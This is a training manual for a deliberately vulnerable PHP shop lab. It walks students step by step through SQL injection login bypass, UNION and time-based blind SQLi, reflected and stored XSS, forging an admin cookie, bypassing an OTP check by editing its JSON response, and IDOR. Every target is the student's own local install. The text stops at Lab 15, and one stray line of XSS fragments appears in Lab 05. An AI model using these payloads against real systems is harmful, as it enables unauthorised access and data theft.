# ACEP Shop VWA Lab — Complete Guide

**Created by Anisetti Chaitanya Eshwar Prasad**

This is the **single guide** for the ACEP TechStore VWA Lab — setup, all 24 student labs, payloads, troubleshooting, and instructor reference.

Intentionally vulnerable. **Educational use on systems you own only.**

**Lab hub in browser:** `{LAB_BASE_URL}lab/index.php`

---

## Author Links

- **Website**: https://chaitanyaeshwarprasad.com
- **Instagram**: https://instagram.com/acep.tech.in.telugu
- **Youtube**: https://youtube.com/@chaitanya.eshwar.prasad
- **LinkedIn**: https://linkedin.com/in/chaitanya-eshwar-prasad
- **GitHub**: https://github.com/chaitanyaeshwarprasad
- **Twitter (X)**: https://x.com/CEP8055
- **Facebook**: https://facebook.com/profile.php?id=61558758082719&mibextid=ZbWKwL
- **YesWeHack**: https://yeswehack.com/hunters/chaitanya-eshwar-prasad#latest-hacktivity

---

## Table of contents

| Part | Section | Content |
|------|---------|---------|
| **0** | [Quick start](#part-0--quick-start-5-minutes) | XAMPP/Kali, base URL, first 3 labs |
| **1** | [Section 1 — Setup](#section-1--before-you-start) | Install, accounts, sample orders |
| **1** | [Section 2 — Burp](#section-2--burp-suite-setup-one-time) | Proxy, Repeater, workflow |
| **1** | [Section 3 — Lab format](#section-3--how-each-lab-is-structured) | How to read each exercise |
| **1** | [Section 4 — Labs 01–08](#section-4--beginner-labs-0108) | Beginner |
| **1** | [Section 5 — Labs 09–16](#section-5--intermediate-labs-0916) | Intermediate |
| **1** | [Section 6 — Labs 17–24](#section-6--advanced-labs-1724) | Advanced |
| **1** | [Section 7 — Payloads](#section-7--payload-cheat-sheet) | Copy-paste cheat sheet |
| **1** | [Section 8 — FAQ](#section-8--troubleshooting-faq) | Troubleshooting |
| **2** | [Instructor reference](#part-2--instructor-reference) | Routes, vulnerability map, UI checklist |

---

# Part 0 — Quick start (5 minutes)

### Start services (Windows / XAMPP)

1. Open **XAMPP Control Panel** → Start **Apache** and **MySQL**.
2. Copy project to `C:\xampp\htdocs\ACEP VWA Lab\`.
3. Import `acep_shop.sql` into database **`acep_shop`** via phpMyAdmin.
4. Open: `http://localhost/ACEP%20VWA%20Lab/` (use `%20` for spaces).

### Kali Linux (one command)

```bash
# First time (creates DB + sample data):
sudo bash kali_setup_lab.sh "/home/kali/ACEP VWA Lab" "ACEP VWA Lab"

# After file updates — keep your DB:
sudo bash kali_setup_lab.sh "/home/kali/ACEP VWA Lab" "ACEP VWA Lab" keep
```

LAN URL: `http://<YOUR_IP>/ACEP%20VWA%20Lab/` — find IP with `hostname -I` (Kali) or `ipconfig` (Windows).

### Base URL rule

Use **one** host per session: `http://localhost/ACEP%20VWA%20Lab/` **or** `http://<STUDENT_PC_IP>/ACEP%20VWA%20Lab/` — do not mix.

### Login accounts

| Role | Username | Password |
|------|----------|----------|
| Admin | `admin` | `admin123` |
| User | `user` | `user123` |

### Verify setup (first 3 labs)

1. Login SQLi: `.../user/login.php` with `admin' -- `
2. Reflected XSS: `.../products/shop.php?q=<script>alert(1)</script>`
3. Product SQLi: `.../products/product.php?id=8%20AND%201=1`

Then continue **Part 1** below in order (Lab 01 → Lab 24).

---

# Part 1 — Student lab manual

## How to use this manual

1. Complete **Section 1** (setup) once.  
2. Complete **Section 2** (Burp) once.  
3. Do labs **in order** (Lab 01 → Lab 24) the first time.  
4. Each lab has the **same structure** so you always know what to do.  
5. Lab list in browser (not shown on the shop homepage):  
   `{LAB_BASE_URL}lab/index.php`

**Base URL for this manual (`{LAB_BASE_URL}`):**

```
http://localhost/ACEP%20VWA%20Lab/
```

If the lab is opened from another device / LAN, replace `localhost` with that student's server IP:

```
http://<STUDENT_PC_IP>/ACEP%20VWA%20Lab/
```

When a step says “open the URL below”, paste it in **Chrome/Edge** address bar.

### URL rule (important for clean output)

- Replace `localhost` with your active host if needed.
- Use this variable mentally in every URL: `{LAB_BASE_URL}`
- Example:
  - `http://localhost/ACEP%20VWA%20Lab/` **or**
  - `http://<STUDENT_PC_IP>/ACEP%20VWA%20Lab/`
- For SQLi URLs typed in browser, encode spaces as `%20`.
- If a URL behaves weird, first test plain baseline URL without payload.

---

## Table of contents

| Section | Content |
|---------|---------|
| [1. Before you start](#section-1--before-you-start) | XAMPP, database, accounts, speed tips |
| [2. Burp Suite setup](#section-2--burp-suite-setup-one-time) | Proxy, Repeater, first capture |
| [3. Lab format explained](#section-3--how-each-lab-is-structured) | How to read each exercise |
| [4. Beginner labs 01–08](#section-4--beginner-labs-0108) | SQLi, XSS, redirects, enumeration |
| [5. Intermediate labs 09–16](#section-5--intermediate-labs-0916) | UNION, cookies, OTP bypass, IDOR |
| [6. Advanced labs 17–24](#section-6--advanced-labs-1724) | Admin, LFI, RCE, SSRF, logic flaws |
| [7. Payload cheat sheet](#section-7--payload-cheat-sheet) | Copy-paste payloads |
| [8. Troubleshooting](#section-8--troubleshooting-faq) | Fixes when something fails |

---

## Section 1 — Before you start

### 1.1 What you need

| Item | Details |
|------|---------|
| OS | Windows with XAMPP (or similar Apache + PHP + MySQL) |
| Browser | Chrome or Edge |
| Optional | Burp Suite Community (for intermediate/advanced labs) |
| Folder | `C:\xampp\htdocs\ACEP VWA Lab\` |

### 1.2 Install the lab (step by step)

| Step | What to do | How you know it worked |
|------|------------|-------------------------|
| **1** | Open **XAMPP Control Panel** | Panel opens |
| **2** | Click **Start** on **Apache** | Apache row turns green |
| **3** | Click **Start** on **MySQL** | MySQL row turns green |
| **4** | Copy the project folder to `C:\xampp\htdocs\ACEP VWA Lab\` | Folder exists in `htdocs` |
| **5** | Open browser → `http://localhost/phpmyadmin` | phpMyAdmin loads |
| **6** | Click **Import** → Choose file `acep_shop.sql` from the project | Import success message |
| **7** | Confirm database name is **`acep_shop`** | Left sidebar shows `acep_shop` |
| **8** | Open `http://localhost/ACEP%20VWA%20Lab/` | ACEP Shop home page loads |

If you open from another device, use your server IP:
`http://<STUDENT_PC_IP>/ACEP%20VWA%20Lab/` (each student uses their own IP).

### 1.2b Kali Linux setup (alternative to XAMPP)

| Step | What to do | How you know it worked |
|------|------------|-------------------------|
| **1** | Copy project to e.g. `/home/kali/ACEP VWA Lab/` | Folder exists |
| **2** | Run first-time setup (creates DB + inserts sample orders): `sudo bash kali_setup_lab.sh "/home/kali/ACEP VWA Lab" "ACEP VWA Lab"` | Script prints `DB connection OK` |
| **3** | Open `http://localhost/ACEP%20VWA%20Lab/` | ACEP Shop home page loads |
| **4** | After instructor sends file updates, re-run with **`keep`** (updates files only, keeps DB): `sudo bash kali_setup_lab.sh "/home/kali/ACEP VWA Lab" "ACEP VWA Lab" keep` | Script completes without resetting orders |

### 1.3 Login accounts (memorize these)

| Role | Username | Password | Use for |
|------|----------|----------|---------|
| Admin | `admin` | `admin123` | Admin panel labs |
| Normal user | `user` | `user123` | IDOR, cart, profile labs |

Sample orders for IDOR labs are inserted automatically — no manual SQL needed:

- **`acep_shop.sql`** — on first database import (XAMPP or Kali)
- **`sql/sample_orders.sql`** — re-applied by `kali_setup_lab.sh` every run (including `keep`)
- **`includes/seed_lab_orders.php`** — auto-inserts on first page load if orders are missing

### 1.4 Sample orders (Lab 13 — IDOR)

Orders **1** and **2** are created **automatically**. You do **not** run any SQL by hand.

| Order ID | Belongs to | Who should see it |
|----------|------------|-------------------|
| 1 | user (`user_id = 2`) | User `user` |
| 2 | admin (`user_id = 1`) | Admin only (IDOR = user sees it anyway) |

**Verify (optional):** log in as `user` / `user123` → **My Orders** should show order **#1**.

On Kali check in terminal: `sudo mariadb acep_shop -e "SELECT id, user_id FROM orders;"`

### 1.5 If pages load very slowly

| Cause | Fix |
|-------|-----|
| MySQL not running | Start MySQL in XAMPP |
| Old URL with `SLEEP(5)` in address bar | Use clean shop URL without payloads |
| Burp intercept stuck ON | Proxy → Intercept → **Intercept is off** |

---

## Section 2 — Burp Suite setup (one time)

### 2.1 Install

| Step | Action |
|------|--------|
| 1 | Download **Burp Suite Community** from PortSwigger |
| 2 | Install and open Burp |
| 3 | Choose **Temporary project** → **Use Burp defaults** → **Start Burp** |

### 2.2 Configure proxy

| Step | Action |
|------|--------|
| 1 | In Burp: **Proxy** → **Proxy settings** |
| 2 | Confirm listener: `127.0.0.1:8080` — **Running** |
| 3 | In Windows: Settings → Network → Proxy → Manual → `127.0.0.1` port `8080`  
   *(Or use FoxyProxy extension in browser)* |
| 4 | In Burp: **Proxy** → **Intercept** → click until it says **Intercept is off** |

### 2.3 Capture your first request

| Step | Action |
|------|--------|
| 1 | With proxy ON, visit `http://localhost/ACEP%20VWA%20Lab/` |
| 2 | In Burp: **Proxy** → **HTTP history** |
| 3 | You should see `GET /ACEP%20VWA%20Lab/index.php` |
| 4 | Right-click that line → **Send to Repeater** |
| 5 | Open **Repeater** tab → click **Send** |
| 6 | Right side **Response** shows HTML — Burp works |

### 2.4 Burp workflow (use for every lab)

```
Browser action → HTTP history → Right-click → Send to Repeater
→ Edit parameter or body → Send → Read Response
```

**Do not** leave **Intercept is on** while browsing — you will block every page.

---

## Section 3 — How each lab is structured

Every lab below includes:

| Block | Meaning |
|-------|---------|
| **Objective** | What you must achieve |
| **Difficulty** | Easy / Medium / Hard |
| **Time** | Approximate minutes |
| **Prerequisites** | Labs or skills needed first |
| **Where** | Exact file and parameter |
| **Why it works** | Short explanation (for your report) |
| **Steps — Browser** | Numbered clicks/URLs |
| **Steps — Burp** | Numbered Burp actions (if applicable) |
| **Success checklist** | Tick each box when done |
| **Common mistakes** | What students often get wrong |

---

## Section 4 — Beginner labs (01–08)

---

### Lab 01 — SQL Injection (login bypass)

| | |
|---|---|
| **Objective** | Log in as admin **without** knowing the real password |
| **Difficulty** | Easy |
| **Time** | 15–20 minutes |
| **Prerequisites** | Section 1 complete |
| **Where** | `user/login.php` — POST fields `username`, `password` |

#### Why it works

The server builds SQL like:

```sql
SELECT * FROM users WHERE (username='YOUR_INPUT') AND password='hash'
```

If you close the quote and add `-- `, the password part is **commented out**. MySQL ignores it.

#### Steps — Browser only

| Step | Action |
|------|--------|
| 1 | Open: `http://localhost/ACEP%20VWA%20Lab/user/login.php` |
| 2 | In **Username or Email**, type exactly: ` admin') or '1'='1'# ` |
| 3 | Important: include the **space** after `#` |
| 4 | In **Password**, type anything (e.g. `test`) |
| 5 | Click **Sign In** |
| 6 | You should land on the home page |
| 7 | Top-right menu should show **admin** (not “Sign in”) |
| 8 | Open: `http://localhost/ACEP%20VWA%20Lab/admin/index.php` |
| 9 | Admin dashboard loads → lab success |

#### Steps — Burp Suite

| Step | Action |
|------|--------|
| 1 | Turn **Intercept on** (one time) |
| 2 | In browser, submit login with any username/password |
| 3 | Burp shows: `POST /ACEP%20VWA%20Lab/user/login.php` |
| 4 | Right-click → **Send to Repeater** |
| 5 | Turn **Intercept off** again |
| 6 | In Repeater **Params** or raw body, set: `username=admin' -- ` |
| 7 | Click **Send** |
| 8 | In **Response**, search for `302` or `Location:` redirect |
| 9 | Follow redirect in browser or confirm session cookie set |

#### Success checklist

- [ ] Logged in without correct password  
- [ ] Username in navbar is `admin`  
- [ ] `/admin/index.php` opens without “access denied”

#### Common mistakes

| Mistake | Fix |
|---------|-----|
| Forgot space after `--` | Use `admin') or '1'='1'#  ` with trailing space |
| Used `#` only on wrong DB | Try `admin' -- ` or `admin' #` |
| Typo in username | Copy payload exactly |

#### Extra payloads

```
' OR '1'='1' --
admin' #
admin') or '1'='1'#
```

---

### Lab 02 — Weak password hashing (MD5)

| | |
|---|---|
| **Objective** | Prove passwords are stored as crackable MD5 hashes |
| **Difficulty** | Easy |
| **Time** | 10 minutes |
| **Where** | Database table `users`, column `password` |

#### Steps — Browser / phpMyAdmin

| Step | Action |
|------|--------|
| 1 | Open `http://localhost/phpmyadmin` |
| 2 | Click database **`acep_shop`** → table **`users`** → **Browse** |
| 3 | Find row **admin** — copy the `password` column (32 hex characters) |
| 4 | Example hash: `21232f297a57a5a743894a0e4a801fc3` |
| 5 | Open [CrackStation](https://crackstation.net/) (lab use only) |
| 6 | Paste hash → submit |
| 7 | Result should show plaintext: **admin** (for default admin hash) |

#### Success checklist

- [ ] Hash is 32 characters (MD5)  
- [ ] You recovered plaintext or explained why MD5 is weak  
- [ ] You can explain: real sites use **bcrypt/Argon2**, not MD5

#### Common mistakes

| Mistake | Fix |
|---------|-----|
| Looking at wrong table | Use `users`, not `products` |

---

### Lab 03 — Open redirect (after login)

| | |
|---|---|
| **Objective** | After login, browser visits a **site you control** in the URL |
| **Difficulty** | Easy |
| **Time** | 10 minutes |
| **Where** | `user/login.php?redirect=` |

#### Why it works

After successful login, the server redirects to whatever URL is in `redirect=` — no allowlist.

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Open: `http://localhost/ACEP%20VWA%20Lab/user/login.php?redirect=https://example.com` |
| 2 | Login: `user` / `user123` |
| 3 | After login, browser should go to **https://example.com** |
| 4 | That proves phishing: victim logs in on real site, then lands on attacker site |

#### Steps — Burp

| Step | Action |
|------|--------|
| 1 | Capture `POST` login in Repeater |
| 2 | Ensure body contains: `redirect=https://example.com` |
| 3 | Send → check **Response** header `Location: https://example.com` |

#### Success checklist

- [ ] Browser left localhost after login  
- [ ] You can explain phishing use case

---

### Lab 04 — SQL Injection (shop search & filters)

| | |
|---|---|
| **Objective** | Break SQL on shop page using `q` or `category` |
| **Difficulty** | Easy |
| **Time** | 20 minutes |
| **Where** | `products/shop.php` — GET `q`, `category`, `filter` |

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Open: `http://localhost/ACEP%20VWA%20Lab/products/shop.php?q='` |
| 2 | Watch for: SQL warning box, empty results, or broken page |
| 3 | Open: `http://localhost/ACEP%20VWA%20Lab/products/shop.php?q=' OR '1'='1' -- ` |
| 4 | You may see **all products** (boolean SQLi) |
| 5 | **Time-based test:** open shop normally and note load time (~1 sec) |
| 6 | Open (copy full URL): `http://localhost/ACEP%20VWA%20Lab/products/shop.php?filter=(SELECT%201%20FROM%20(SELECT%20SLEEP(5))x)` |
| 7 | Page should take **about 10+ extra seconds** → blind SQLi proof (shop runs 2 SQL queries) |

#### Steps — Burp

| Step | Action |
|------|--------|
| 1 | Browse shop with proxy on |
| 2 | **HTTP history** → `GET shop.php` → **Send to Repeater** |
| 3 | Add param: `filter=(SELECT 1 FROM (SELECT SLEEP(5))x)` |
| 4 | Click **Send** — note **Response received** time in Burp (~10+ sec) |

#### Success checklist

- [ ] SQL error OR timing delay OR all products shown  
- [ ] You identified parameter: `q` or `category`

#### Common mistakes

| Mistake | Fix |
|---------|-----|
| Page slow forever | You left SLEEP URL bookmarked — use clean `shop.php` |
| No delay | Use `filter=(SELECT 1 FROM (SELECT SLEEP(5))x)` — plain `SLEEP` in `category`/`sort` is skipped on MariaDB |

---

### Lab 05 — Reflected XSS (shop search)

| | |
|---|---|
| **Objective** | Run JavaScript in the browser via search box |
| **Difficulty** | Easy |
| **Time** | 10 minutes |
| **Where** | `products/shop.php?q=` |

#### Why it works

Search text is printed in the HTML **heading without encoding** → browser runs your script.

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Open: `http://localhost/ACEP%20VWA%20Lab/products/shop.php?q=<script>alert('XSS')</script>` |
| 2 | If popup **alert** appears → reflected XSS confirmed |
| 3 | If blocked, try: `http://localhost/ACEP%20VWA%20Lab/products/shop.php?q=<img src=x onerror=alert(1)>` |
" onclick=alert(1)//<button ' onclick=alert(1)//> */ alert(1)// 

#### Steps — Burp

| Step | Action |
|------|--------|
| 1 | Repeater GET with `q=<img src=x onerror=alert(document.domain)>` |
| 2 | In **Response**, search for your payload — it must appear **unescaped** in HTML |

#### Success checklist

- [ ] Alert box ran  
- [ ] You see your payload in page source (Ctrl+U) without `&lt;` encoding

---

### Lab 06 — SQL Injection (product ID)

| | |
|---|---|
| **Objective** | Prove SQL runs your input — true vs false conditions change the page |
| **Difficulty** | Easy |
| **Time** | 10 minutes |
| **Where** | `products/product.php?id=` |

The query is `WHERE id = $id` with **no validation** — you can append `AND` / `OR` in the URL.

Use **product 8** (*4K Action Camera*) so results are easy to spot.

#### Steps — Browser

| Step | URL (`id=` value) | What you should see |
|------|-------------------|---------------------|
| 1 | `8` | **4K Action Camera** product page |
| 2 | `8 AND 1=1` | Same product — **true** condition still matches |
| 3 | `8 AND 1=2` | **Product not found** — **false** condition blocks the row |
| 4 | `999` | **Product not found** — invalid ID |
| 5 | `999 OR 1=1` | **Pro Laptop Z1** (product 1) — OR makes the query always true |

Encoded (spaces as `%20`):

```
{LAB_BASE_URL}products/product.php?id=8
{LAB_BASE_URL}products/product.php?id=8%20AND%201=1
{LAB_BASE_URL}products/product.php?id=8%20AND%201=2
{LAB_BASE_URL}products/product.php?id=999
{LAB_BASE_URL}products/product.php?id=999%20OR%201=1
```

#### Why `1 OR 1=1` looks the same as `id=1`

Both return product **1** as the first row — there is nothing to compare. Use **`999 OR 1=1`** vs **`999`** instead (not found → product appears).

#### Copy-safe payloads

```text
id=8
id=8%20AND%201=1
id=8%20AND%201=2
id=999
id=999%20OR%201=1
```

Do **not** stop halfway (`id=8 AND` or `id=8 OR`) — that is invalid SQL and shows **Product not found**.

#### Success checklist

- [ ] `8 AND 1=1` shows product 8; `8 AND 1=2` shows **Product not found**  
- [ ] `999` not found; `999 OR 1=1` shows a real product  
- [ ] You can explain that `id` is injected into SQL as raw text

---

### Lab 06b — Guest order tracking SQLi

| | |
|---|---|
| **Objective** | Read order data **without logging in** |
| **Difficulty** | Easy |
| **Time** | 15 minutes |
| **Where** | `products/track_order.php?order_id=` |

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Open: `http://localhost/ACEP%20VWA%20Lab/products/track_order.php` |
| 2 | Enter Order ID: `1` → click **Track** |
| 3 | You should see order for user **user** (address, total) |
| 4 | Enter Order ID: `1 OR 1=1` → click **Track** |
| 5 | You may see **another user's order** (admin order) — data leak |

#### Success checklist

- [ ] Viewed order without account  
- [ ] SQLi payload changed which order appears

---

### Lab 07 — Stored XSS (product reviews)

| | |
|---|---|
| **Objective** | JavaScript runs for **every visitor** who views the review |
| **Difficulty** | Easy |
| **Time** | 15 minutes |
| **Where** | `products/product.php` — POST `review_text` |

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Open any product, e.g. `product.php?id=1` |
| 2 | Scroll to **Leave a Review** |
| 3 | In review text, paste: `<img src=x onerror=alert('Stored XSS')>` |
| 4 | Choose rating → click **POST REVIEW** |
| 5 | Page reloads |
| 6 | Alert runs again → **stored** (saved in database) |
| 7 | Open same URL in **another browser** → alert runs there too |

#### Steps — Burp

| Step | Action |
|------|--------|
| 1 | Intercept review POST |
| 2 | Change `review_text=` to your payload |
| 3 | Forward → reload product page |

#### Success checklist

- [ ] Payload persists after refresh  
- [ ] You can explain difference: reflected vs stored

---

### Lab 08 — User enumeration (login messages)

| | |
|---|---|
| **Objective** | Discover if a username exists from **error text** |
| **Difficulty** | Easy |
| **Time** | 10 minutes |
| **Where** | `user/login.php` |

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Open login page |
| 2 | Username: `admin` — Password: `wrongpassword` → Submit |
| 3 | Read error: **"Invalid password for this account."** → username **exists** |
| 4 | Username: `notrealuser99999` — Password: `anything` → Submit |
| 5 | Read error: **"No account found..."** → username **does not exist** |
| 6 | Attacker builds valid username list for brute force |

#### Success checklist

- [ ] Two different messages observed  
- [ ] You documented which message means “user exists”

---

## Section 5 — Intermediate labs (09–16)

---

### Lab 09 — UNION-based SQL Injection (`product.php?id=`)

| | |
|---|---|
| **Objective** | Use `UNION SELECT 1,2,3,4,5,6,7,8` in **`id=`**, then replace **2** with `VERSION()` |
| **Difficulty** | Easy |
| **Time** | 20 minutes |
| **Prerequisites** | Lab 06 (same page, same `id=` param) |
| **Where** | **`products/product.php?id=`** |

Same product page as Lab 06 — injection is in the **`id`** URL parameter (no quotes needed).

#### 8 columns

| Col | Field | Test value |
|-----|--------|------------|
| 1 | id | 1 |
| 2 | **name** | **2** → then **VERSION()** (also big page title) |
| 3 | description | 3 |
| 4 | price | 4 |
| 5 | category | 5 |
| 6 | image | 6 |
| 7 | stock | 7 |
| 8 | rating | 8 |

UNION output appears in the **normal product layout** (title, description, price, category, etc.) — no special lab UI on the page.

---

#### Step 1 — Column test

```
{LAB_BASE_URL}products/product.php?id=-1 UNION SELECT 1,2,3,4,5,6,7,8
```

(URL-encode spaces as `%20` if needed.)

| You should see |
|----------------|
| Product **title** (name) = **2** |
| **Description** = 3, **price** = 4, **category** breadcrumb = 5 |

---

#### Step 2 — Database version (replace `2` with `VERSION()`)

```
{LAB_BASE_URL}products/product.php?id=-1 UNION SELECT 1,VERSION(),3,4,5,6,7,8
```

| You should see |
|----------------|
| Product **title** shows DB version (e.g. `10.11.6-MariaDB`) |

---

#### Steps — Burp (optional)

| Step | Action |
|------|--------|
| 1 | **Repeater** → `GET product.php?id=1` |
| 2 | Change `id` to: `-1 UNION SELECT 1,2,3,4,5,6,7,8` → **Send** |
| 3 | Change to: `-1 UNION SELECT 1,VERSION(),3,4,5,6,7,8` → **Send** |

#### Success checklist

- [ ] Used **`id=`** on `product.php` (not shop category)  
- [ ] Step 1: title **2**, description **3**, price **4**, etc.  
- [ ] Step 2: **VERSION()** in the product **title**  

#### Common mistakes

| Mistake | Fix |
|---------|-----|
| Used shop `category=` | Use **`product.php?id=`** |
| `UNION SELECT 1,2,3` only | Need **8** numbers |
| Used `0' UNION` with quotes | This page uses **numeric** id — use `-1 UNION SELECT ...` (no `'`) |
| Redirect to shop | Wrong column count — try adding/removing numbers until the page loads |

---

### Lab 10 — Blind SQLi (time-based)

| | |
|---|---|
| **Objective** | Prove SQLi when **no data** appears on screen |
| **Difficulty** | Medium |
| **Time** | 15 minutes |
| **Where** | `products/shop.php?filter=` or `?q=` |

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Open normal shop — count seconds until loaded (~1 s) |
| 2 | Open: |

```
http://localhost/ACEP%20VWA%20Lab/products/shop.php?filter=(SELECT%201%20FROM%20(SELECT%20SLEEP(5))x)
```

**Alternate (same `q` param as boolean SQLi):**

```
http://localhost/ACEP%20VWA%20Lab/products/shop.php?q=%27%20AND%20(SELECT%201%20FROM%20(SELECT%20SLEEP(5))x)%20AND%20%271%27=%271%23

(SELECT 1 FROM (SELECT SLEEP(5))x)

```

(`#` ends the SQL comment — works better than `--` here.)

| Step | Action |
|------|--------|
| 3 | Page should take **~10+ seconds longer** (two SQL queries on shop page) |
| 4 | Compare with `filter=(SELECT 1 FROM (SELECT SLEEP(0))x)` for baseline |

#### Success checklist

- [ ] Clear timing difference  
- [ ] You can explain “blind” = no visible data, only delay

---

### Lab 11 — Cookie forgery & hijacking (admin access)

| | |
|---|---|
| **Objective** | Become admin by editing cookie **without password** |
| **Difficulty** | Medium |
| **Time** | 20 minutes |
| **Where** | Cookie `acep_auth` — set in `login.php`, read in `includes/functions.php` |

#### Cookie format

```
Plaintext:  user_id|username|role
Admin:      1|admin|admin
Base64:     MXxhZG1pbnxhZG1pbg==
```

Use **base64** in browser, not plain text.

#### Install Cookie-Editor (one time)

| Step | Action |
|------|--------|
| 1 | Install **Cookie-Editor** extension (Chrome Web Store or Firefox Add-ons — search `Cookie-Editor`) |
| 2 | Pin the extension to your toolbar (puzzle icon → pin) |
| 3 | All cookie steps below use **Cookie-Editor**, not F12 DevTools |

#### Steps — Browser (forge admin) with Cookie-Editor

| Step | Action |
|------|--------|
| 1 | **Logout first:** `{LAB_BASE_URL}user/logout.php` |
| 2 | Open: `{LAB_BASE_URL}` (home page must be loaded for Cookie-Editor to target this site) |
| 3 | Click the **Cookie-Editor** extension icon in the toolbar |
| 4 | Find `acep_auth` — if it exists, click **Delete** (trash icon) |
| 5 | Click **+** (Add cookie) |
| 6 | Set: **Name** `acep_auth` · **Value** `MXxhZG1pbnxhZG1pbg==` · **Path** `/` · **Domain** `localhost` (or leave as shown) |
| 7 | Save / close Cookie-Editor |
| 8 | **Refresh** the page (F5) |
| 9 | Navbar shows **admin** |
| 10 | Open `{LAB_BASE_URL}admin/index.php` — dashboard loads |

#### Steps — Burp (optional)

| Step | Action |
|------|--------|
| 1 | After logout, Repeater **GET** `index.php` |
| 2 | Add header: `Cookie: acep_auth=MXxhZG1pbnxhZG1pbg==` |
| 3 | Send → Response shows admin UI |

#### Success checklist

- [ ] Admin panel accessible without admin password  
- [ ] You logged out before forge test  
- [ ] You understand unsigned cookie = anyone can edit

#### Common mistakes

| Mistake | Fix |
|---------|-----|
| Cookie ignored | **Logout** first — active PHP session blocks the cookie |
| Pasted `1|admin|admin` raw | Value must be **base64**: `MXxhZG1pbnxhZG1pbg==` |
| Wrong path | Path must be `/` in Cookie-Editor |
| Cookie-Editor empty | Open the lab URL first, then click the extension |
| No change after edit | **Refresh** the page (F5) after saving the cookie |

---

### Lab 12 — OTP bypass (Burp — intercept & edit JSON response)

| | |
|---|---|
| **Objective** | Change password with a **wrong OTP** by editing the server JSON response in Burp |
| **Difficulty** | Medium |
| **Time** | 20 minutes |
| **Prerequisites** | Burp Section 2 |
| **Where** | `user/profile.php` → `user/otp_verify.php` (JSON) |

#### Why it works

When you set a **new password** on Profile, the browser first calls `otp_verify.php`.  
The server returns JSON like:

```json
{
  "success": false,
  "valid": false,
  "otp_valid": false,
  "message": "Invalid OTP"
}
```

The page **trusts this JSON** and sets a hidden flag `otp_client_verified=1` if `"valid": true`.  
The server then **skips OTP re-check** — classic client-side trust bug.  
You intercept the **response** in Burp, change `"valid": false` → `"valid": true`, and the password changes without the real OTP.

#### Before you start

| Item | Value |
|------|--------|
| Login | `user` / `user123` |
| New password (example) | `HackedPass123` |
| OTP to type (wrong on purpose) | `000000` |
| Burp proxy | `127.0.0.1:8080` |

---

#### Steps — Burp (response intercept)

**Part A — Setup Burp to catch responses**

| Step | Do this | You should see |
|------|---------|----------------|
| **1** | Open Burp → **Proxy** → **Intercept** | Intercept panel |
| **2** | Click **Open browser** or set system/browser proxy to `127.0.0.1:8080` | Traffic in HTTP history |
| **3** | **Proxy** → **Intercept** → **Intercept settings** (gear) | Rules dialog |
| **4** | Enable **Intercept responses** | Response rules section |
| **5** | Add rule: URL contains `otp_verify.php` → **Intercept** | Rule saved |
| **6** | Turn **Intercept on** | Waiting for traffic |

**Part B — Trigger OTP check with wrong code**

| Step | Do this | You should see |
|------|---------|----------------|
| **7** | Login: `user` / `user123` | Navbar: **user** |
| **8** | Open `{LAB_BASE_URL}user/profile.php` | Profile form + yellow lab hint with DEBUG OTP |
| **9** | **New Password:** `HackedPass123` | — |
| **10** | **OTP:** `000000` (wrong on purpose) | — |
| **11** | Click **UPDATE PROFILE** | Burp catches **response** from `otp_verify.php` |

**Part C — Edit JSON and forward**

| Step | Do this | You should see |
|------|---------|----------------|
| **12** | In Burp **Intercept** tab, view the **Response** body (JSON) | `"valid": false` |
| **13** | Change the JSON to: | — |

```json
{
  "success": true,
  "valid": true,
  "otp_valid": true,
  "message": "OTP verified"
}
```

| Step | Do this | You should see |
|------|---------|----------------|
| **14** | Click **Forward** until request completes | Green **Profile updated successfully!** |
| **15** | **Logout** → login with `user` / **`HackedPass123`** | Login works — OTP was bypassed |

#### Alternate — Burp HTTP history (no response intercept rule)

| Step | Action |
|------|--------|
| 1 | Submit profile with wrong OTP (Intercept **off**) |
| 2 | **Proxy** → **HTTP history** → find `POST otp_verify.php` |
| 3 | Right-click → **Send to Repeater** |
| 4 | In Repeater, edit **Response** manually to `"valid": true` (for learning only) |
| 5 | For live bypass, use **response intercept** steps above |

#### Success checklist

- [ ] Used **wrong OTP** (`000000`)  
- [ ] Edited **JSON response** (not the request) in Burp  
- [ ] Profile showed **updated successfully**  
- [ ] Login works with **new password** without knowing real OTP  
- [ ] You can explain: **never trust client-side OTP validation**  

#### Common mistakes

| Problem | Fix |
|---------|-----|
| Only intercepting requests | Enable **Intercept responses** for `otp_verify.php` |
| Edited request instead of response | Change the **Response** tab JSON body |
| No `otp_verify.php` in Burp | Fill **New Password** field — empty password skips OTP API |
| Alert “Invalid OTP” | You forwarded before editing JSON — try again |
| Login fails after | Use the **new** password you set (`HackedPass123`) |
| Burp shows no traffic | Browser proxy must be `127.0.0.1:8080` |

---

### Lab 13 — IDOR (order details)

| | |
|---|---|
| **Objective** | View **another user's order** by changing `id` |
| **Difficulty** | Medium |
| **Time** | 15 minutes |
| **Where** | `user/order_detail.php?id=` |
| **Prerequisites** | Sample orders (auto — Section 1.4) |

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Login: `user` / `user123` |
| 2 | Go to **My Orders** (profile menu) |
| 3 | Open order **#1** (your order) — note address |
| 4 | In address bar, change URL to: `order_detail.php?id=2` |
| 5 | You should see **admin's order** (different address / ACEP HQ) |
| 6 | You accessed data that should require admin or order owner |

#### Steps — Burp

| Step | Action |
|------|--------|
| 1 | Repeater GET `order_detail.php?id=1` |
| 2 | Change to `id=2` → Send |
| 3 | Compare response HTML for other user's email/address |

#### Success checklist

- [ ] Saw order that belongs to user_id 1 while logged in as user  
- [ ] You can define IDOR in one sentence for report

---

### Lab 14 — IDOR (API — no login)

| | |
|---|---|
| **Objective** | Get user JSON by changing `id` — **no authentication** |
| **Difficulty** | Medium |
| **Time** | 10 minutes |
| **Where** | `api/user.php?id=` |

#### Steps — Browser

| Step | Action |
|------|--------|
| 1 | Open: `http://localhost/ACEP%20VWA%20Lab/api/user.php?id=1` |
| 2 | JSON shows admin email, role |
| 3 | Change to: `api/user.php?id=2` |
| 4 | JSON shows normal user data |
| 5 | Try also: `api/get_user.php?id=1` if available |

#### Success checklist

- [ ] JSON returned without login  
- [ ] Changing `id` changes whose data appears

---

### Lab 15 — Stored XSS (bio → admin view)

| | |
|---|---|
| **Objective** | XSS in user bio runs in **admin's browser** |
| **Difficulty** | Medium |
| **Time** | 20 minutes |
